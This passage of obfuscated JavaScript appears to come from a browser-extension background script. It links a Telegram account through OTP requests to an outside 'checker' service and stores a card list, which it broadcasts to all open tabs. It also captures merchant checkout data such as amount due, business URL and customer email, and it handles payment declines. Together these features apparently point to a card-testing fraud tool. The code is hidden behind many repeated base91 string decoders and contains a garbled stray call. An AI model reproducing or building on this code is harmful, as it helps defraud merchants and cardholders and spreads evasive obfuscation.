 * SUMMARY: Issues HTTP requests, then serializes values to JSON and notifies external webhook endpoints. Takes 4 arguments (telegramid, callback, callback_2, arg_4_2). Returns computed values.
 */
function issueHttpRequest(telegramid, callback, callback_2, arg_4_2) {
  if (!arg_4_2) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    arg_4_2 = function (callArgumentFifth) {
      if (typeof decodedStringCache[callArgumentFifth] === "undefined") {
        return (decodedStringCache[callArgumentFifth] = callback_2(stringList[callArgumentFifth]));
      }
      return decodedStringCache[callArgumentFifth];
    };
  }
  if (!callback_2) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    callback_2 = function (callArgumentFifth) {
      var base91Alphabet =
          'jFfW|3(0[k}~9oS]drER$XV`_Dv?+b61;Z@7xOe4iC^8MUBztKH,g=%n&I)sTqAwYm"N>P.Lhu!caQp5#{Jl2<*y:/G',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  const telegramidMap = telegramid.telegramId;
  if (!telegramidMap) {
    callback({
      ["status"]: "Telegram ID not provided",
    });
    return;
  }
  fetch("https://v2checker.club/service2/api/otp", {
    ["method"]: "POST",
    ["headers"]: {
      ["Content-Type"]: "application/json",
    },
    ["body"]: JSON.stringify({
      ["telegramId"]: telegramidMap,
    }),
  })
    .then((json) => {
      return json.json();
    })
    .then(
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (status). Returns computed values.
       */
      (status) => {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
         */
        function fulfilledHandler(callArgumentFifth) {
          var base91Alphabet =
              'A*DJTUbHFjCL/mZYf&9@V=5e`}cn0,d46_|~NKQpyrxB>:M#zI7PkoWE8ls<Ovu$G{S!1][g+"iw3^qthXaR);.(?%2',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentOther,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentFifth || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentOther = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentOther |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentOther & 255);
                callArgumentOther >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = fulfilledHandler(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        callback({
          ["status"]: status.status === "OTP sent" ? "OTP sent" : "Failed to send OTP",
          ["data"]: status,
        });
      },
    )
    .catch(
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (message). Returns computed values.
       */
      (message) => {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
         */
        function rejectionHandler(callArgumentFifth) {
          var base91Alphabet =
              'ufNIKPLC/`bF0@6sOd!{t5VQ=D)T:vxYhl%?#_U}X&<;M>9jwz3p,W["$gR|1e(].H~BAZG2ryE8J47k*+^caSnomiq',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentOther,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentFifth || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentOther = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentOther |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentOther & 255);
                callArgumentOther >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = rejectionHandler(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        console.error("Background: Error sending OTP:", message);
        callback({
          ["status"]: "Failed to send OTP",
          ["error"]: message.message,
        });
      },
    );
}
// ── function: chrome.storage.local.set, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Issues HTTP requests, then reads and writes extension storage and serializes values to JSON and reads the system clock. Takes 4 arguments (callArgumentFifth, callback, callback_2, arg_4_3). Returns computed values.
 */
function issueHttpRequestAlt(callArgumentFifth, callback, callback_2, arg_4_3) {
  if (!arg_4_3) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
     */
    arg_4_3 = function (callArgumentAgain) {
      if (typeof decodedStringCache[callArgumentAgain] === "undefined") {
        return (decodedStringCache[callArgumentAgain] = callback_2(stringList[callArgumentAgain]));
      }
      return decodedStringCache[callArgumentAgain];
    };
  }
  if (!callback_2) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
     */
    callback_2 = function (callArgumentAgain) {
      var base91Alphabet =
          '#KhBmUkCoYOFNfE549p!ueHil/.Pb6x{V~AJ(IQ:Mj$3TgStD`"svy%*|=rLa1qX[<@d_}zR?;087]&Gc)wWn+2^>,Z',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentMore,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentAgain || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentMore = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentMore |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentMore & 255);
            callArgumentMore >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  const { ["telegramId"]: callArgumentOther, ["otp"]: callArgumentBackup } = callArgumentFifth;
  if (!callArgumentOther || !callArgumentBackup) {
    callback({
      ["status"]: "Telegram ID and OTP are required",
    });
    return;
  }
  fetch("https://v2checker.club/service2/api/otp/verify", {
    ["method"]: "POST",
    ["headers"]: {
      ["Content-Type"]: "application/json",
    },
    ["body"]: JSON.stringify({
      ["telegramId"]: callArgumentOther,
      ["otp"]: callArgumentBackup,
    }),
  })
    .then((json) => {
      return json.json();
    })
    .then(
      /*
       * SUMMARY: Reads and writes extension storage, then reads the system clock and notifies external webhook endpoints. Takes one argument (status). Returns computed values.
       */
      (status) => {
        if (status.status === "OTP verified") {
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
           */
          function fulfilledHandler(callArgumentAgain) {
            var base91Alphabet =
                '.Pj)mY"9{f]Ho$Q+xu(rRScZ;AO/z@5LqMya|&K:bp%4e7?8nG<1Jikt>I=BTv36F,[sV^NW}20*dCD!g#XUl_`wEh~',
              encodedText,
              encodedLength,
              outputBytes,
              callArgumentMore,
              loopCounterNext,
              lastValue,
              charIndex;
            encodedText = "" + (callArgumentAgain || "");
            encodedLength = encodedText.length;
            outputBytes = [];
            callArgumentMore = 0;
            loopCounterNext = 0;
            lastValue = -1;
            for (charIndex = 0; charIndex < encodedLength; charIndex++) {
              var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
              if (indexofMap === -1) continue;
              if (lastValue < 0) {
                lastValue = indexofMap;
              } else {
                lastValue += indexofMap * 91;
                callArgumentMore |= lastValue << loopCounterNext;
                loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                do {
                  outputBytes.push(callArgumentMore & 255);
                  callArgumentMore >>= 8;
                  loopCounterNext -= 8;
                } while (loopCounterNext > 7);
                lastValue = -1;
              }
            }
            if (lastValue > -1) {
              outputBytes.push((callArgumentMore | (lastValue << loopCounterNext)) & 255);
            }
            return callbackFnNext(outputBytes);
          }
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
           */
          function getDecodedString(decodeFn) {
            if (typeof decodedStringCache[decodeFn] === "undefined") {
              return (decodedStringCache[decodeFn] = fulfilledHandler(stringList[decodeFn]));
            }
            return decodedStringCache[decodeFn];
          }
          keywordTagAlt = callArgumentOther;
          callArgumentNext = true;
          chrome.storage.local.set(
            {
              ["telegramId"]: callArgumentOther,
              ["linked"]: true,
              ["linkTime"]: Date.now(),
            },
            () => {
              callback({
                ["status"]: "OTP verified and account linked",
              });
            },
          );
        } else {
          callback({
            ["status"]: "Invalid OTP",
          });
        }
      },
    )
    .catch(
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
       */
      (callArgumentAgain) => {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentMore). Returns computed values.
         */
        function rejectionHandler(callArgumentMore) {
          var base91Alphabet =
              'ABCYDqX%w8jO"tzs)6=7f_l{p5`!~,u(]E9MQxcV|/*vTm1bS}nyF:^W2GHoeIi&k$a#4;@>0.3J<g?[+hdPKZNRrLU',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentLater,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentMore || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentLater = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentLater |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentLater & 255);
                callArgumentLater >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentLater | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = rejectionHandler(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        console.error("Background: Error verifying OTP:", callArgumentAgain);
        callback({
          ["status"]: "Verification failed",
        });
      },
    );
}
// ── function: chrome.storage.local.set, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Sends messages to the extension runtime, then reads and writes extension storage and inspects browser tabs. Takes 2 arguments (cardlist, callback). Returns computed values.
 */
function sendRuntimeMessage(cardlist, callback) {
  emptyList = cardlist.cardList;
  callArgumentExtra = 0;
  chrome.storage.local.set(
    {
      ["cardList"]: emptyList,
    },
    /*
     * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Returns computed values.
     */
    () => {
      callback({
        ["status"]: "Card list set successfully",
      });
      chrome.tabs.query(
        {},
        /*
         * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (items). Returns computed values.
         */
        (items) => {
          items.forEach(
            /*
             * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (callArgumentFifth). Returns computed values.
             */
            (callArgumentFifth) => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
               */
              function forEachAction(callArgumentOther) {
                var base91Alphabet =
                    'AbOMHsKqUZSBoPQjfnlXgdaLJCDherEicI/=u._RF$m4+]Y5G[kvtTzVN8W#(?26w><&9;~:@)^0!`x,{"*y}31%|p7',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentBackup,
                  loopCounterNext,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentOther || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentBackup = 0;
                loopCounterNext = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentBackup |= lastValue << loopCounterNext;
                    loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentBackup & 255);
                      callArgumentBackup >>= 8;
                      loopCounterNext -= 8;
                    } while (loopCounterNext > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = forEachAction(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              chrome.tabs.sendMessage(callArgumentFifth.id, {
                ["type"]: "CARD_LIST_UPDATED",
                ["cardList"]: emptyList,
              });
            },
          );
        },
      );
    },
  );
}
// ── function: data: "status", "Payment decline handled" ──
function callbackFnThird(callArgumentFifth, callback) {
  callback({
    ["status"]: "Payment decline handled",
  });
}
// ── function: data: "businessUrl", "customerEmail" ──
/*
 * SUMMARY: Runs a block of module logic. Takes 2 arguments (buildAmountDueBusinessUrl, arg_2_11). Returns computed values.
 */
function callbackFnFourth(buildAmountDueBusinessUrl, arg_2_11) {
  if (arg_2_11 !== null) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    function callbackFnBackup(callArgumentFifth) {
      var base91Alphabet =
          '(1_4~=9$73?0gbDp[r6`s/z8iAhtyNc#.B*xZfOIe>wl:"G!HF&+}oRWYLq)M^nm]aC,5|X;KjkS@{<PEQdTvVJUu2%',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    let getMap = map.get(arg_2_11) || {};
    if (buildAmountDueBusinessUrl.amountDue !== null && buildAmountDueBusinessUrl.amountDue !== undefined) {
      getMap.lastValidAmount = buildAmountDueBusinessUrl.amountDue;
    }
    getMap.paymentInfo = {
      ...(getMap.paymentInfo || {}),
      ...buildAmountDueBusinessUrl,
      ["businessUrl"]: buildAmountDueBusinessUrl.businessUrl || getMap.paymentInfo?.businessUrl || null,
      ["customerEmail"]: buildAmountDueBusinessUrl.customerEmail || getMap.paymentInfo?.customerEmail || null,
      ["successUrl"]: buildAmountDueBusinessUrl.successUrl || getMap.paymentInfo?.successUrl || null,
    };
    map.set(arg_2_11, getMap);
  }
}
// ── function: data: "businessUrl", "customerEmail" ──
/*
 * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentFifth, buildBusinessUrlCustomerEmail). Returns computed values.
 */
function callbackFnFifth(callArgumentFifth, buildBusinessUrlCustomerEmail) {
  if (callArgumentFifth !== null) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
     */
    function callbackFnBackup(callArgumentOther) {
      var base91Alphabet =
          'x.2~1*#iSZE:aWF,|[>8e_Kt@0T]w"Ulh}RQ7pNA)gjnbm`$(9<&fGkDJ4c=Xyd%sL?Oq3;V/v{r6^zBP+!oCIMHuY5',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentBackup,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentOther || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentBackup = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentBackup |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentBackup & 255);
            callArgumentBackup >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    let getMap = map.get(callArgumentFifth) || {};
    if (buildBusinessUrlCustomerEmail && Object.keys(buildBusinessUrlCustomerEmail).length > 0) {
      getMap.paymentInfo = {
        ...(getMap.paymentInfo || {}),
        ...buildBusinessUrlCustomerEmail,
        ["businessUrl"]: buildBusinessUrlCustomerEmail.businessUrl || getMap.paymentInfo?.businessUrl || null,
        ["customerEmail"]: buildBusinessUrlCustomerEmail.customerEmail || getMap.paymentInfo?.customerEmail || null,
        ["successUrl"]: buildBusinessUrlCustomerEmail.successUrl || getMap.paymentInfo?.successUrl || null,
      };
    }
    map.set(callArgumentFifth, getMap);
    computedNumber = [callArgumentFifth];
    oAanbjn("oMWfhm", "TxnLjrmeO9", "8AN4eLGiRG").yLv52Hb6rp;
  }
}
// ── function: chrome.storage.local.get, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Sends messages to the extension runtime, then reads and writes extension storage and schedules delayed work and inspects browser tabs. Takes 2 arguments (callArgumentFifth, callback). Returns computed values.
 */
function loadFromLocalStoreScreenshotnameformat(callArgumentFifth, callback) {
  if (!callback) {
    /*
     * SUMMARY: Runs a block of module logic. Returns computed values.
     */
    callback = function () {
      (
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (buildVersionEncode). Returns computed values.
         */
        function (buildVersionEncode) {
          var fromcharcodeMap = String.fromCharCode,
            computedNumberAlt,
            computedNumberNext,
            computedNumberVariant;
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
           */
          function callbackFnBackup(items) {
            var emptyListNext = [],
              i,
              loopCounterNext,
              computedNumberExtra,
              computedNumberSecond;
            i = 0;
            loopCounterNext = items.length;
            computedNumberExtra = void 0x0;
            computedNumberSecond = void 0x0;
            while (i < loopCounterNext) {
              computedNumberExtra = items.charCodeAt(i++);
              /* 64512 => numeric constant used in the surrounding arithmetic (computedNumberExtra >= 55296 && computedNumberExtra <= 56319 && i < loopCounterNext ? (com) */
              /* 56319 => numeric constant used in the surrounding arithmetic (computedNumberExtra >= 55296 && computedNumberExtra <= 56319 && i < loopCounterNext ? (com) */
              /* 56320 => numeric constant used in the surrounding arithmetic (computedNumberExtra >= 55296 && computedNumberExtra <= 56319 && i < loopCounterNext ? (com) */
              /* 65536 => UTF-16 code unit range (2^16) */
              /* 55296 => numeric constant used in the surrounding arithmetic (computedNumberExtra >= 55296 && computedNumberExtra <= 56319 && i < loopCounterNext ? (com) */
              /* 1023 => numeric constant used in the surrounding arithmetic (computedNumberExtra >= 55296 && computedNumberExtra <= 56319 && i < loopCounterNext ? (com) */
              computedNumberExtra >= 55296 && computedNumberExtra <= 56319 && i < loopCounterNext
                ? ((computedNumberSecond = items.charCodeAt(i++)),
                  (computedNumberSecond & 0xfc00) == 56320
                    ? emptyListNext.push(((computedNumberExtra & 1023) << 10) + (computedNumberSecond & 1023) + 65536)
                    : (emptyListNext.push(computedNumberExtra), i--))
                : emptyListNext.push(computedNumberExtra);
            }
            return emptyListNext;
          }
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
           */
          function helper(items) {
            var loopCounterNext = items.length,
              i,
              computedNumberExtra,
              keywordTagVariant;
            i = -1;
            computedNumberExtra = void 0x0;
            keywordTagVariant = "";
            while (++i < loopCounterNext) {
              computedNumberExtra = items[i];
              /* 65535 => numeric constant used in the surrounding arithmetic (if (computedNumberExtra > 65535) { computedNumberExtra -= 65536; keywordTagVariant += from) */
              if (computedNumberExtra > 65535) {
                computedNumberExtra -= 65536;
                keywordTagVariant += fromcharcodeMap(((computedNumberExtra >>> 10) & 1023) | 55296);
                computedNumberExtra = 56320 | (computedNumberExtra & 1023);
              }
              keywordTagVariant += fromcharcodeMap(computedNumberExtra);
            }
            return keywordTagVariant;
          }
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (tostring).
           */
          function callbackFnAgain(tostring) {
            /* 57343 => numeric constant used in the surrounding arithmetic (if (tostring >= 55296 && tostring <= 57343) { throw Error("Lone surrogate U+" + tostring.t) */
            if (tostring >= 55296 && tostring <= 57343) {
              throw Error("Lone surrogate U+" + tostring.toString(16).toUpperCase() + " is not a scalar value");
            }
          }
          function helper_5(callArgumentOther, arg_2_12) {
            return fromcharcodeMap(((callArgumentOther >> arg_2_12) & 63) | 128);
          }
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
           */
          function helper_2(callArgumentOther) {
            var keywordTagVariant;
            /* 4294967168 => large offset constant used by the obfuscated arithmetic */
            if ((callArgumentOther & 0xffffff80) == 0) {
              return fromcharcodeMap(callArgumentOther);
            }
            keywordTagVariant = "";
            /* 4292870144 => large offset constant used by the obfuscated arithmetic */
            /* 4294901760 => large offset constant used by the obfuscated arithmetic */
            /* 4294965248 => large offset constant used by the obfuscated arithmetic */
            if ((callArgumentOther & 0xfffff800) == 0) {
              /* 192 => numeric constant used in the surrounding arithmetic (keywordTagVariant = fromcharcodeMap(callArgumentOther >> 6 & 31 | 192);) */
              keywordTagVariant = fromcharcodeMap(((callArgumentOther >> 6) & 31) | 192);
            } else if ((callArgumentOther & 0xffff0000) == 0) {
              callbackFnAgain(callArgumentOther);
              /* 224 => numeric constant used in the surrounding arithmetic (keywordTagVariant = fromcharcodeMap(callArgumentOther >> 12 & 15 | 224);) */
              keywordTagVariant = fromcharcodeMap(((callArgumentOther >> 12) & 15) | 224);
              keywordTagVariant += helper_5(callArgumentOther, 6);
            } else if ((callArgumentOther & 0xffe00000) == 0) {
              /* 240 => numeric constant used in the surrounding arithmetic (keywordTagVariant = fromcharcodeMap(callArgumentOther >> 18 & 7 | 240);) */
              keywordTagVariant = fromcharcodeMap(((callArgumentOther >> 18) & 7) | 240);
              keywordTagVariant += helper_5(callArgumentOther, 12);
              keywordTagVariant += helper_5(callArgumentOther, 6);
            }
            keywordTagVariant += fromcharcodeMap((callArgumentOther & 63) | 128);
            return keywordTagVariant;
          }
          /*
           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns a result.
           */
          function helper_3(callArgumentOther) {
            var localStateNext = callbackFnBackup(callArgumentOther),
              loopCounterNext,
              i,
              computedNumberExtra,
              keywordTagVariant;
            loopCounterNext = localStateNext.length;
            i = -1;
            computedNumberExtra = void 0x0;
            keywordTagVariant = "";
            while (++i < loopCounterNext) {
              computedNumberExtra = localStateNext[i];
              keywordTagVariant += helper_2(computedNumberExtra);
            }
            return keywordTagVariant;
          }
          /*
           * SUMMARY: Runs a block of module logic. Returns computed values.
           */
          function helper_4() {
            var callArgumentOther;
            if (computedNumberVariant >= computedNumberNext) {
              throw Error("Invalid byte index");
            }
            callArgumentOther = computedNumberAlt[computedNumberVariant] & 255;
            computedNumberVariant++;
            if ((callArgumentOther & 192) == 128) {
              return callArgumentOther & 63;
            }
            throw Error("Invalid continuation byte");
          }
          /*
           * SUMMARY: Runs a block of module logic. Returns computed values.
           */
          function callbackFnMore() {
            var callArgumentOther, computedNumberExtra, computedNumberSecond, computedNumberThird, computedNumberFourth;
            computedNumberExtra = void 0x0;
            computedNumberSecond = void 0x0;
            computedNumberThird = void 0x0;
            computedNumberFourth = void 0x0;
            if (computedNumberVariant > computedNumberNext) {
              throw Error("Invalid byte index");
            }
            if (computedNumberVariant == computedNumberNext) {
              return false;
            }
            callArgumentOther = computedNumberAlt[computedNumberVariant] & 255;
            computedNumberVariant++;
            if ((callArgumentOther & 128) == 0) {
              return callArgumentOther;
            }
            if ((callArgumentOther & 224) == 192) {
              computedNumberExtra = helper_4();
              computedNumberFourth = ((callArgumentOther & 31) << 6) | computedNumberExtra;
              if (computedNumberFourth >= 128) {
                return computedNumberFourth;
              } else {
                throw Error("Invalid continuation byte");
              }
            }
            if ((callArgumentOther & 240) == 224) {
              computedNumberExtra = helper_4();
              computedNumberSecond = helper_4();
              computedNumberFourth =
                ((callArgumentOther & 15) << 12) | (computedNumberExtra << 6) | computedNumberSecond;
              /* 2048 => numeric constant used in the surrounding arithmetic (if (computedNumberFourth >= 0x800) { callbackFnAgain(computedNumberFourth); return compute) */
              if (computedNumberFourth >= 0x800) {
                callbackFnAgain(computedNumberFourth);
                return computedNumberFourth;
              } else {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                 */
                function callbackFnLater(callArgumentBackup) {
                  var base91Alphabet =
                      '.48;~dW?e_U&o$>xs6=y|CwBF]3h`Sb*rGt{7HDO(i,PZ5A+EQjVYv%n9)MXIJuT:qplf!m2/1"@g^<L[cz0NkKa#}R',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    callArgumentAgain,
                    loopCounterNext,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentBackup || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  callArgumentAgain = 0;
                  loopCounterNext = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (indexofMap === -1) continue;
                    if (lastValue < 0) {
                      lastValue = indexofMap;
                    } else {
                      lastValue += indexofMap * 91;
                      callArgumentAgain |= lastValue << loopCounterNext;
                      loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(callArgumentAgain & 255);
                        callArgumentAgain >>= 8;
                        loopCounterNext -= 8;
                      } while (loopCounterNext > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
                  }
                  return callbackFnNext(outputBytes);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                 */
                function getDecodedString(decodeFn) {
                  if (typeof decodedStringCache[decodeFn] === "undefined") {
                    return (decodedStringCache[decodeFn] = callbackFnLater(stringList[decodeFn]));
                  }
                  return decodedStringCache[decodeFn];
                }
